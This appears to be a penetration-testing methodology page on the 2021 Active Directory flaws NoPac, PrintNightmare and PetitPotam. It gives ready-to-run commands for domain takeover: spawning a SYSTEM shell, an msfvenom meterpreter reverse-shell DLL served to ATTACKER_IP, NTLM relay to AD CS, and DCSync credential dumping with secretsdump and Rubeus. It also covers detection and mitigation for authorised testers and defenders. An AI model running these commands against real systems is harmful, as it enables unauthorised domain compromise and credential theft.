---
layout: book
title: "Bleeding-Edge Vulnerabilities"
subtitle: "NoPac, PrintNightmare and PetitPotam: known, serious flaws that still appear in real environments"
permalink: /methodology/ad-enumeration/bleeding-edge/
---

These three vulnerabilities were disclosed in 2021. Each one can take over a domain from a standard user or an unauthenticated position, if the patches are missing. Check for them early, because they are quick to test and each one is a strong finding if the domain is still vulnerable. Test only on systems you are authorised to attack, and confirm the patch level before you run any exploit.

## NoPac (SamAccountName spoofing)

NoPac is two flaws that together allow privilege escalation from any standard domain user to Domain Admin in one command:

- **CVE-2021-42278.** A bypass in the Security Account Manager (SAM) that lets a computer account be renamed to match a domain controller's name, without the trailing `$`.
- **CVE-2021-42287.** A flaw in the Kerberos PAC handling in AD DS. It lets the KDC issue a ticket for the DC's name when the renamed computer requests one, so the attacker receives a TGT as the DC.

The exploit takes advantage of the default `ms-DS-MachineAccountQuota` value of 10. That lets any authenticated user add up to ten computer accounts. Rename one to a DC's name, request a TGT, rename it back, and the KDC issues a ticket as the DC. If the quota is set to 0, the attack will not work, because the user cannot add a computer account.

Check whether the DC is vulnerable with the scanner. It needs one domain user:

```bash
sudo python3 scanner.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -use-ldap
```

The output shows the `ms-DS-MachineAccountQuota` value and whether a TGT was issued.

Get a shell as Administrator:

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 -shell --impersonate administrator -use-ldap
```

The tool opens a semi-interactive shell over SMB using `smbexec.py`. It also saves the TGT it obtained, which you can use for pass-the-ticket or DCSync.

DCSync the built-in administrator:

```bash
sudo python3 noPac.py CORP.LOCAL/USER_A:PASS -dc-ip DC_IP -dc-host DC01 --impersonate administrator -use-ldap -dump -just-dc-user CORP/administrator
```

Note on detection: `smbexec.py` creates a service and writes a batch file for every command. That leaves service-creation events (7045) and file writes in the logs.

## PrintNightmare

PrintNightmare is a flaw in the Print Spooler service, which runs on all Windows systems by default. It allows remote code execution as SYSTEM, and so privilege escalation, when the spooler is reachable.

Check whether the MS-RPRN and MS-PAR interfaces are exposed:

```bash
rpcdump.py @DC_IP | egrep 'MS-RPRN|MS-PAR'
```

If both protocols appear, the spooler's RPC interfaces are reachable.

Build a DLL payload with msfvenom, then host it on an SMB share you control:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=ATTACKER_IP LPORT=8080 -f dll > backupscript.dll
sudo smbserver.py -smb2support CompData /path/to/backupscript.dll
```

Set up a Metasploit handler for `multi/handler` with the same payload and port. Then run the exploit against the target. The target loads the DLL from your share as SYSTEM:

```bash
sudo python3 CVE-2021-1675.py CORP.LOCAL/USER_A:PASS@DC_IP '\\ATTACKER_IP\CompData\backupscript.dll'
```

If it works, the handler gets a SYSTEM shell.

Mitigation: disable the Print Spooler on domain controllers and on any host that does not print. Install the patches for the CVEs in this family.

## PetitPotam (MS-EFSRPC)

PetitPotam uses the Encrypting File System Remote (MS-EFSRPC) protocol to coerce a domain controller into authenticating to another host over NTLM. It works over port 445 through the Local Security Authority Remote Protocol (LSARPC).

When Active Directory Certificate Services (AD CS) is in use, this becomes a domain takeover. The authentication from the DC is relayed to the CA's web enrollment page, and the CA issues a certificate for the DC's machine account. That certificate can then be used to request a TGT, and the TGT can be used to DCSync. The attack needs no credentials.

Start `ntlmrelayx` against the CA's web enrollment page, using the DomainController template:

```bash
sudo ntlmrelayx.py -debug -smb2support --target http://CA01.CORP.LOCAL/certsrv/certfnsh.asp --adcs --template DomainController
```

If you do not know where the CA is, use a tool such as `certi` to find it.

In a second terminal, coerce the DC to authenticate to your host:

```bash
python3 PetitPotam.py ATTACKER_IP DC_IP
```

`ntlmrelayx` prints the base64-encoded certificate for the DC when the relay succeeds.

Request a TGT for the DC's machine account with the certificate:

```bash
python3 /opt/PKINITtools/gettgtpkinit.py CORP.LOCAL/DC01$ -pfx-base64 CERT_FROM_RELAY dc01.ccache
export KRB5CCNAME=dc01.ccache
```

DCSync with the TGT:

```bash
secretsdump.py -just-dc-user CORP/administrator -k -no-pass "DC01$"@DC01.CORP.LOCAL
```

Get the NT hash for the DC's account from its TGT. `getnthash.py` uses Kerberos U2U to request a ticket to itself with the PAC, which contains the NT hash, and decrypts it with the AS-REP key that came with the TGT:

```bash
python3 /opt/PKINITtools/getnthash.py -key AES_KEY CORP.LOCAL/DC01$
```

With that hash, DCSync works without the TGT:

```bash
secretsdump.py -just-dc-user CORP/administrator "DC01$"@DC_IP -hashes LM_HASH:NTLM_HASH
```

From Windows, Rubeus requests and loads the ticket for the DC's machine account in one step:

```powershell
.\Rubeus.exe asktgt /user:DC01$ /certificate:CERT_BASE64 /ptt
```

Then run mimikatz in the same session to DCSync.

Mitigation for PetitPotam:

- Enable Extended Protection for Authentication on the CA's web enrollment site.
- Require SSL for web enrollment and the certificate enrollment web service, so only HTTPS connections are accepted.
- Disable NTLM on domain controllers where your environment allows it.
- Disable NTLM for IIS on the AD CS servers that run web enrollment.
- Restrict NTLM on the AD CS servers with Group Policy.

## Defensive notes

- Keep DCs patched. The CVEs on this page all have fixes.
- Set `ms-DS-MachineAccountQuota` to 0 unless you have a reason for it.
- Disable the Print Spooler on DCs.
- Harden AD CS: HTTPS only, EPA on, and NTLM relay mitigations in place.
